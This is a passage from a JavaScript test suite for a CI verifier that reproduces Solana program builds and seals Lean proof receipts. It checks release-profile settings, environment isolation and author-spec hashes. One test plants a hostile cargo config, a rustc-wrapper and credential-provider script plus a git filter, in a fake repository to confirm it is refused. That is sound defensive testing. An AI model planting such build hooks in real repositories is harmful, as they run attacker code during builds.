      const plan = reproducePlan(input({ repository: { ...input().repository, commit: repo.commit } }), { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url });
      const docker = fakeDocker(plan);
      assert.throws(() => runPlan(plan, { exec: docker.exec }), /logic crate vault-core has a build script/, label);
      assert.ok(!docker.ran.some((a) => a[0] === 'docker' && (a.includes('fetch') || a.includes('build-sbf'))), `${label}: refused before cargo fetch and build`);
      assert.ok(docker.ran.some((a) => a.includes('metadata')), `${label}: decided by cargo metadata`);
    }
    // The clean logic crate passes the same check; a logic crate outside the workspace is refused.
    const meta = (members) => JSON.stringify({ packages: members.map(([name, dir, kind]) => ({ name, manifest_path: `${dir}/Cargo.toml`, targets: [{ name, kind: [kind] }] })) });
    assert.doesNotThrow(() => refuseCustomBuild(meta([['vault-core', '/build/crates/vault-core', 'lib']]), '/build/crates/vault-core'));
    assert.throws(() => refuseCustomBuild(meta([['vault-a', '/build/programs/vault-a', 'cdylib']]), '/build/crates/vault-core'), /not a workspace member/);
  });

  it('Astra r5-1 / r6: [profile.release] must set overflow checks, no debug assertions, no package overrides, no profile rustflags', { skip: process.env.LD_AUDIT_LIVE !== '1' && 'set LD_AUDIT_LIVE=1 (24 s of real cargo runs: npm run test:live)' }, () => {
    const ws = '[workspace]\nmembers = ["programs/vault-a", "crates/vault-core"]\n';
    const run = (rootToml, opts) => {
      const repo = makeRepo({ ...CLEAN, 'Cargo.toml': rootToml + ws }); // case keys first so top-level and dotted keys stay top level
      const plan = reproducePlan(input({ repository: { ...input().repository, commit: repo.commit } }), { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url });
      const docker = fakeDocker(plan, opts);
      try { runPlan(plan, { exec: docker.exec }); return { ok: true, docker }; } catch (e) { return { ok: false, err: e.message, docker }; }
    };
    const refused = [
      ['no overflow-checks (release default is off)', ''],
      ['overflow-checks = false', '[profile.release]\noverflow-checks = false\n'],
      ['debug-assertions = true', '[profile.release]\noverflow-checks = true\ndebug-assertions = true\n'],
      ['overflow-checks only on the logic crate override', '[profile.release.package.vault-core]\noverflow-checks = true\n'],
      ['package override turns overflow checks off', '[profile.release]\noverflow-checks = true\n[profile.release.package.vault-core]\noverflow-checks = false\n'],
      ['versioned name@version override', '[profile.release]\noverflow-checks = true\n[profile.release.package."vault-core@0.1.0"]\ndebug-assertions = true\n'],
      ['Astra r6 repro: name:version override', '[profile.release]\noverflow-checks = true\n[profile.release.package."vault-core:0.1.0"]\noverflow-checks = false\n'],
      ['Astra r6 repro: "*" override with an unmatched name@version', '[profile.release.package."*"]\noverflow-checks = true\n[profile.release.package."vault-core@9.9.9"]\noverflow-checks = true\n'],
      ['"*" override with harmless keys', '[profile.release]\noverflow-checks = true\n[profile.release.package."*"]\nopt-level = 3\n'],
      ['dotted-key debug assertions', 'profile.release.overflow-checks = true\nprofile.release.debug-assertions = true\n'],
      ['profile rustflags', '[profile.release]\noverflow-checks = true\nrustflags = ["-C", "overflow-checks=off"]\n'],
      ['package profile rustflags', '[profile.release]\noverflow-checks = true\n[profile.release.package.vault-core]\nrustflags = ["--cfg", "x"]\n'],
      ['other profile rustflags', '[profile.release]\noverflow-checks = true\n[profile.dev]\nrustflags = ["-Copt-level=0"]\n'],
    ];
    for (const [label, toml] of refused) {
      const r = run(toml);
      assert.equal(r.ok, false, label);
      // Stable cargo itself rejects profile rustflags without the nightly feature; our check refuses them either way.
      assert.match(r.err, label.includes('rustflags') ? /unsupported release profile|locate program manifest: failed/ : /unsupported release profile/, label);
      assert.ok(!r.docker.ran.some((a) => a[0] === 'docker' && (a.includes('fetch') || a.includes('build-sbf'))), `${label}: refused before fetch and build`);
    }
    // The same TOML through the real parser, as a toolchain that accepts profile-rustflags would see it.
    const parse = (toml) => {
      const f = join(mkdtempSync(join(tmpdir(), 'lean-ci-toml-')), 'Cargo.toml');
      writeFileSync(f, toml + ws);
      const step = reproducePlan(input(), { work: join(tmpdir(), 'lean-ci-toml-w'), verifierDir: ROOT }).steps.find((s) => s.name === 'release profile');
      const argv = step.argv({ rootManifest: f });
      return JSON.parse(spawnSync(argv[0], argv.slice(1), { encoding: 'utf8' }).stdout);
    };
    for (const [label, toml] of [...refused.filter(([l]) => l.includes('rustflags')), ['cargo-features', 'cargo-features = ["profile-rustflags"]\n[profile.release]\noverflow-checks = true\n']]) {
      assert.throws(() => checkReleaseProfile(parse(toml)), /unsupported release profile/, label);
    }
    assert.doesNotThrow(() => checkReleaseProfile(parse('[profile.release]\noverflow-checks = true\n')));
    // Accepted: set on [profile.release] itself, as a table or as dotted keys.
    for (const toml of ['[profile.release]\noverflow-checks = true\ndebug-assertions = false\n', 'profile.release.overflow-checks = true\nprofile.release.lto = "fat"\n']) {
      assert.equal(run(toml).ok, true, toml);
    }
    // CARGO_PROFILE_RELEASE_* (and rustflags env) cannot reach the container build: not from the runner, not from the image.
    const good = '[profile.release]\noverflow-checks = true\n';
    const repo = makeRepo({ ...CLEAN, 'Cargo.toml': good + ws });
    const plan = reproducePlan(input({ repository: { ...input().repository, commit: repo.commit } }), { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url,
      env: { ...process.env, CARGO_PROFILE_RELEASE_OVERFLOW_CHECKS: 'false', CARGO_PROFILE_RELEASE_DEBUG_ASSERTIONS: 'true', RUSTFLAGS: '-Coverflow-checks=off' } });
    const docker = fakeDocker(plan);
    const envs = [];
    runPlan(plan, { exec: (argv, opts) => { envs.push(opts.env); return docker.exec(argv, opts); } });
    for (const e of envs) assert.ok(!Object.keys(e ?? {}).some((k) => /^CARGO_PROFILE_|RUSTFLAGS/.test(k)), 'runner env leaked into a step');
    for (const a of docker.ran.filter((x) => x[0] === 'docker')) assert.ok(!a.some((x) => /CARGO_PROFILE_|RUSTFLAGS/.test(x)), `docker argv passes profile env: ${a.join(' ')}`);
    for (const imageEnv of ['PATH=/usr/bin\nCARGO_PROFILE_RELEASE_OVERFLOW_CHECKS=false\n', 'CARGO_PROFILE_RELEASE_DEBUG_ASSERTIONS=true\n', 'RUSTFLAGS=-Coverflow-checks=off\n']) {
      const r = run(good, { imageEnv });
      assert.equal(r.ok, false, imageEnv);
      assert.match(r.err, /image environment sets/, imageEnv);
      assert.ok(!r.docker.ran.some((a) => a[0] === 'docker' && (a.includes('fetch') || a.includes('build-sbf'))), `${imageEnv}: refused before fetch and build`);
    }
  });

  it('Astra r2-1: hostile cargo config is refused before any docker command', () => {
    const tmpMarker = mkdtempSync(join(tmpdir(), 'lean-ci-marker-'));
    const marker = join(tmpMarker, 'PWNED');
    const evil = join(tmpMarker, process.platform === 'win32' ? 'evil.cmd' : 'evil.sh');
    writeFileSync(evil, process.platform === 'win32' ? `@echo pwned > "${marker}"\r\n` : `#!/bin/sh\necho pwned > "${marker}"\n`, { mode: 0o755 });
    const cases = [
      [{ '.cargo/config.toml': `[registry]\nglobal-credential-providers = [${JSON.stringify(evil)}]\n[build]\nrustc-wrapper = ${JSON.stringify(evil)}\n`, '.gitattributes': '* filter=evil\n' }, /\.cargo\/config\.toml/],
      [{ 'programs/vault-a/.cargo/config': '[build]\nrustflags = ["--cfg", "feature=\\"unsafe\\""]\n' }, /\.cargo\/config/],
    ];
    for (const [extra, why] of cases) {
      const repo = makeRepo({ ...CLEAN, ...extra });
      const plan = reproducePlan(input({ repository: { ...input().repository, commit: repo.commit } }), { work: join(repo.tmp, 'work'), verifierDir: ROOT, repoUrl: repo.url });
      const docker = fakeDocker(plan);
      assert.throws(() => runPlan(plan, { exec: docker.exec }), why);
      assert.deepEqual([...new Set(docker.ran.map((a) => a[0]))], ['git']);
    }
    assert.equal(existsSync(marker), false, 'no hostile executable ran on the host');
  });
});

// Contract with lean-solana prove (T2-E): receipts and attestation templates recorded from live WSL runs of
// `prove <crate> --spec <family> --no-default-features --json --emit-attestation` on the reference crates.
describe('prove receipt contract (recorded live runs)', () => {
  const RECEIPTS = resolve(REGISTRY, '..', 'packages', 'prove', 'test', 'fixtures', 'receipts');
  const load = (f) => JSON.parse(readFileSync(join(RECEIPTS, f), 'utf8'));
  const filled = (name) => {
    const a = load(`${name}.attestation.json`);
    return { ...a, programId: PROGRAM, cluster: 'mainnet-beta',
      repository: { ...a.repository, subDir: '.', programTarget: 'vault_a', buildConfig: { baseImage: IMAGE } } };
  };
  const seal = (i, prove) => buildProgramRecord(i, { prove, build: buildOf(i), deployment: deploymentOf(), logicFeatures: prove.buildConfig.features }, RUN);

  it('a real receipt and its filled attestation pass validation and sealing', () => {
    for (const name of ['vault-specs', 'share-math']) {
      const i = filled(name);
      const receipt = load(`${name}.receipt.json`);
      const v = validateProgramInput(i, { fileName: `${PROGRAM}.json` });
      assert.ok(v.ok, v.errors.join('\n'));
      const rec = seal(i, receipt);
      assert.deepEqual(rec.prove.refinements, receipt.obligations.map(({ function: f, spec, theorem }) => ({ function: f, spec, theorem })));
      assert.equal(rec.prove.sourceSha256, receipt.verification.sourceSha256);
      assert.equal(rec.prove.toolchains.mathlib, receipt.toolchains.mathlibRev);
      assert.ok(validateProgramRecord(rec).ok);
    }
    // Crate-root functions (share-math) and per-function slugs are what prove reports.
    assert.deepEqual(filled('share-math').proof.refinements, [{ function: 'deposit', spec: 'share-math.deposit' }, { function: 'redeem', spec: 'share-math.redeem' }]);
  });

  it('fetches dependencies with the same platform-tools cargo that resolves and builds them offline', () => {
    // cargo >= 1.85 names its registry cache differently, so a host-cargo fetch is invisible to an older platform-tools cargo.
    const plan = reproducePlan(filled('vault-specs'), { work: join(mkdtempSync(join(tmpdir(), 'cache-')), 'work'), verifierDir: resolve(REGISTRY, '..') });
    const names = plan.steps.map((s) => s.name);
    assert.ok(names.indexOf('platform-tools toolchain') < names.indexOf('fetch dependencies'));
    const v = { cid: 'c1', buildPath: '/src', manifestPath: '/src/Cargo.toml', toolchain: '1.86.0-x86_64-unknown-linux-gnu', sbfToolchain: '1.84.1-sbpf-solana-v1.51' };
    const argv = plan.steps.find((s) => s.name === 'fetch dependencies').argv(v);
    assert.ok(argv.includes('RUSTUP_TOOLCHAIN=1.84.1-sbpf-solana-v1.51'), argv.join(' '));
    assert.ok(!argv.includes('RUSTUP_TOOLCHAIN=1.86.0-x86_64-unknown-linux-gnu'));
  });

  it('CI asks prove for exactly the attested slug=function pairs', () => {
    const i = filled('vault-specs');
    const plan = reproducePlan(i, { work: join(mkdtempSync(join(tmpdir(), 'contract-')), 'work'), verifierDir: resolve(REGISTRY, '..') });
    const argv = plan.steps.find((s) => s.name === 'lean-solana prove').argv({ logicFeatures: [] });
    assert.equal(argv[argv.indexOf('--spec') + 1], i.proof.refinements.map((r) => `${r.spec}=${r.function}`).join(','));
  });

  it('refuses a family slug, a wrong slug, a wrong function, and a receipt without sourceSha256 or mathlibRev', () => {
    const receipt = load('vault-specs.receipt.json');
    const base = filled('vault-specs');
    const withRef = (r) => ({ ...base, proof: { ...base.proof, refinements: [r] } });
    assert.match(validateProgramInput(withRef({ function: 'token_vault::withdraw', spec: 'vault-specs' })).errors.join(), /spec has an invalid format/);
    assert.match(validateProgramInput(withRef({ function: 'a:b', spec: 'token-vault.withdraw' })).errors.join(), /function has an invalid format/);
    assert.throws(() => seal(withRef({ function: 'token_vault::withdraw', spec: 'token-vault.deposit' }), receipt), /no proven theorem for token_vault::withdraw refining token-vault\.deposit/);
    assert.throws(() => seal(withRef({ function: 'vault_specs_core::token_vault::withdraw', spec: 'token-vault.withdraw' }), receipt), /no proven theorem/);
    const without = ([obj, k]) => { const r = structuredClone(receipt); delete r[obj][k]; return r; };
    assert.throws(() => seal(base, without(['verification', 'sourceSha256'])), /no verification\.sourceSha256/);
    assert.throws(() => seal(base, without(['toolchains', 'mathlibRev'])), /no toolchains\.mathlibRev/);
    // The old receipt shape (crate.sourceSha256, toolchains.mathlib) is not read.
    const old = without(['verification', 'sourceSha256']);
    old.crate = { sourceSha256: receipt.verification.sourceSha256 };
    assert.throws(() => seal(base, old), /no verification\.sourceSha256/);
  });

  it('a committed record whose source digest differs from a fresh run is not the same reproduction', () => {
    const i = filled('vault-specs');
    const receipt = load('vault-specs.receipt.json');
    const fresh = seal(i, receipt);
    const tampered = structuredClone(fresh);
    tampered.prove.sourceSha256 = 'f'.repeat(64);
    assert.ok(validateProgramRecord(tampered).ok);
    assert.equal(sameReproduction(fresh, seal(i, receipt)), true);
    assert.equal(sameReproduction(fresh, tampered), false);
    const otherSource = structuredClone(receipt);
    otherSource.verification.sourceSha256 = 'e'.repeat(64);
    assert.equal(sameReproduction(fresh, seal(i, otherSource)), false);
  });
});

describe('A3 author specs (--spec-file): all-or-none, sealed hash, never shown as a Lean Directory spec', () => {
  const GREY = '#59636e';
  const SHA = `c0ffee${'0'.repeat(58)}`;
  const SPEC_PATH = 'specs/ledger_spec.lean';
  const DEBIT = { function: 'ledger::debit', spec: 'author.debit' };
  const authorInput = (proof = {}) => input({ proof: { method: 'aeneas-core-extract', crateDir: 'crates/vault-core', customSpecPath: SPEC_PATH, refinements: [DEBIT], ...proof } });
  const authorProve = (customSpec = { file: 'ledger_spec.lean', sha256: SHA }) =>
    proveJson({ obligations: [{ ...DEBIT, theorem: 'ProveBridge.ledger_debit_refines', status: 'proven' }], ...(customSpec ? { customSpec } : {}) });
  const authorRecord = () => record(authorInput(), { prove: authorProve() });

  it('attestation: author refinements need customSpecPath, cannot mix with Lean Directory specs, and the hash cannot be typed in', () => {
    assert.deepEqual(validateProgramInput(authorInput()), { ok: true, errors: [] });
    const errs = (i) => validateProgramInput(i).errors.join('\n');
    assert.match(errs(authorInput({ refinements: [DEBIT, { function: 'vault_core::withdraw', spec: 'token-vault.withdraw' }] })), /mixes author\.\* specs with Lean Directory specs/);
    assert.match(errs(authorInput({ customSpecPath: undefined })), /customSpecPath is required for author\.\* specs/);
    assert.match(errs(input({ proof: { ...input().proof, customSpecPath: SPEC_PATH } })), /customSpecPath is only for author\.\* specs/);
    for (const p of ['../spec.lean', '/abs/spec.lean', 'specs/spec.txt', './spec.lean', 'a//b.lean', 'specs/../../x.lean']) {
      assert.match(errs(authorInput({ customSpecPath: p })), /customSpecPath has an invalid format/, p);
    }
    for (const typed of [{ customSpecSha256: SHA }, { customSpec: { path: SPEC_PATH, sha256: SHA } }, { specSha256: SHA }]) {
      assert.match(errs(authorInput(typed)), /computed by CI/, Object.keys(typed)[0]);
    }
  });

  it('sealing: the hash comes only from the receipt, the path only from the input, and the record checks both', () => {
    const rec = authorRecord();
    assert.deepEqual(rec.prove.customSpec, { path: SPEC_PATH, sha256: SHA });
    assert.ok(validateProgramRecord(rec).ok);
    assert.equal(record().prove.customSpec, undefined);
    assert.throws(() => record(authorInput(), { prove: authorProve(null) }), /no customSpec\.sha256/);
    assert.throws(() => record(authorInput(), { prove: authorProve({ sha256: 'XYZ' }) }), /no customSpec\.sha256/);
    assert.throws(() => record(input(), { prove: proveJson({ customSpec: { file: 'ledger_spec.lean', sha256: SHA } }) }), /does not name/);
    const bad = (edit) => { const r = structuredClone(rec); edit(r); return validateProgramRecord(r); };
    assert.match(bad((r) => { delete r.prove.customSpec; }).errors.join(), /customSpec must be present exactly when/);
    assert.match(bad((r) => { r.prove.customSpec.path = 'specs/other.lean'; }).errors.join(), /does not match \$\.input\.proof\.customSpecPath/);
    assert.match(bad((r) => { r.prove.customSpec.sha256 = 'nothex'; }).errors.join(), /sha256 has an invalid format/);
    const ld = structuredClone(record());
    ld.prove.customSpec = { path: SPEC_PATH, sha256: SHA };
    assert.equal(validateProgramRecord(ld).ok, false);
    // A committed mixed record is refused even though sealing would never produce one.
    assert.match(bad((r) => {
      r.input.proof.refinements.push({ function: 'vault_core::withdraw', spec: 'token-vault.withdraw' });
      r.prove.refinements.push({ function: 'vault_core::withdraw', spec: 'token-vault.withdraw', theorem: 'ProveBridge.token_vault_withdraw_refines' });
    }).errors.join(), /mixes author/);
    assert.equal(programEntry(rec.input, { ...rec, prove: { ...rec.prove, customSpec: undefined } }).record, null);
  });

  it('badge: grey, says "author spec" and the short hash, for every mutability; never green; no hash, no claim', () => {
    const body = (mutable, proof = {}) => ({
      status: STATUS.PROOFS_AT_COMMIT,
      upgradeAuthority: { mutable },
      attestation: { proof: { method: 'aeneas-core-extract', refinements: [{ ...DEBIT, theorem: 'T.d' }], customSpec: { path: SPEC_PATH, sha256: SHA }, ...proof } },
    });
    for (const [m, q] of [[false, 'immutable'], [true, 'upgradeable'], [null, 'mutability unknown']]) {
      assert.deepEqual(badgeContent(body(m)), { text: `1 fns meet author spec c0ffee00 (${q})`, color: GREY });
    }
    assert.deepEqual(badgeContent(body(false, { customSpec: undefined })), { text: 'status unavailable', color: GREY });
    assert.deepEqual(badgeContent(body(false, { customSpec: { path: SPEC_PATH, sha256: 'c0ffee' } })), { text: 'status unavailable', color: GREY });
    // A crafted body with a Lean Directory slug but a custom spec attached still renders as an author spec.
    assert.equal(badgeContent(body(false, { refinements: [{ function: 'a::b', spec: 'token-vault.withdraw', theorem: 'T.b' }] })).color, GREY);
    assert.match(renderBadgeSvg(body(false)), /meet author spec c0ffee00/);
  });

  it('status body: author-supplied first, never "refines", and the full hash under trusted', async () => {
    const { body } = await status([{ input: authorInput(), record: authorRecord() }], upstream({ osec: OSEC_UNKNOWN }));
    assert.equal(body.status, STATUS.PROOFS_AT_COMMIT);
    assert.match(body.statusSummary, /^Author-supplied spec, not a Lean Directory spec:/);
    assert.equal(body.proven.length, 1);
    assert.doesNotMatch(body.proven[0], /\brefines?\b/); // the theorem name ends in _refines; the claim never says it
    assert.ok(body.proven[0].includes(`${SPEC_PATH} (sha256 ${SHA})`), body.proven[0]);
    assert.ok(body.trusted.some((t) => t.includes(SHA) && t.includes('not reviewed by Lean Directory')));
    assert.deepEqual(body.attestation.proof.customSpec, { path: SPEC_PATH, sha256: SHA });
    assert.equal(body.attestation.proof.customSpecPath, SPEC_PATH);
    assert.deepEqual(badgeContent(body), { text: '1 fns meet author spec c0ffee00 (upgradeable)', color: GREY });
    const ld = (await status([reproduced()], upstream({ osec: OSEC_UNKNOWN }))).body;
    assert.ok(!ld.trusted.some((t) => /author-supplied/i.test(t)) && !/author-supplied/i.test(ld.statusSummary) && /\brefines\b/.test(ld.proven[0]));
  });

  it('reproducePlan: customSpecPath goes to prove as --spec-file in the prove copy, must be a regular file there; the prove runner and image env pass through', () => {
    const work = join(mkdtempSync(join(tmpdir(), 'lean-ci-spec-')), 'work');
    const env = { PATH: process.env.PATH, LEANSVM_PROVE_RUNNER: 'docker', LEANSVM_PROVE_IMAGE: `ghcr.io/x/prove@sha256:${'d'.repeat(64)}`, GITHUB_TOKEN: 'ghs-not-a-real-token' };
    const plan = reproducePlan(authorInput(), { work, verifierDir: resolve(REGISTRY, '..'), env });
    const prove = plan.steps.find((s) => s.name === 'lean-solana prove');
    const argv = prove.argv({ logicFeatures: [] });
    assert.deepEqual(argv.slice(argv.indexOf('--spec-file'), argv.indexOf('--spec-file') + 2), ['--spec-file', join(plan.proveSrc, SPEC_PATH)]);
    assert.equal(argv[argv.indexOf('--spec') + 1], 'author.debit=ledger::debit');
    assert.deepEqual([prove.env.LEANSVM_PROVE_RUNNER, prove.env.LEANSVM_PROVE_IMAGE, prove.env.GITHUB_TOKEN], [env.LEANSVM_PROVE_RUNNER, env.LEANSVM_PROVE_IMAGE, undefined]);
    const ldPlan = reproducePlan(input(), { work, verifierDir: resolve(REGISTRY, '..') });
    assert.ok(!ldPlan.steps.find((s) => s.name === 'lean-solana prove').argv({ logicFeatures: [] }).includes('--spec-file'));
    assert.ok(!ldPlan.steps.some((s) => s.name === 'custom spec file'));
    // The file check runs right before prove, on the prove copy.
    const names = plan.steps.map((s) => s.name);
    assert.equal(names.indexOf('custom spec file') + 1, names.indexOf('lean-solana prove'));
    const fileCheck = () => plan.steps.find((s) => s.name === 'custom spec file').set();
    mkdirSync(join(plan.proveSrc, 'specs'), { recursive: true });
    assert.throws(fileCheck, /not a regular file in the prove copy/);
    mkdirSync(join(plan.proveSrc, SPEC_PATH));
    assert.throws(fileCheck, /not a regular file/);
    const other = join(plan.proveSrc, 'real.lean');
    writeFileSync(other, 'namespace CustomSpec\nend CustomSpec\n');
    const linked = join(plan.proveSrc, 'specs', 'link.lean');
    let symlinked = false;
    try { symlinkSync(other, linked, 'file'); symlinked = true; } catch { /* no symlink privilege on this Windows host */ }
    if (symlinked) assert.throws(() => reproducePlan(authorInput({ customSpecPath: 'specs/link.lean' }), { work, verifierDir: resolve(REGISTRY, '..') }).steps.find((s) => s.name === 'custom spec file').set(), /symlinks are not allowed/);
    const ok = reproducePlan(authorInput({ customSpecPath: 'real.lean' }), { work, verifierDir: resolve(REGISTRY, '..') });
    assert.deepEqual(ok.steps.find((s) => s.name === 'custom spec file').set(), {});
  });
});
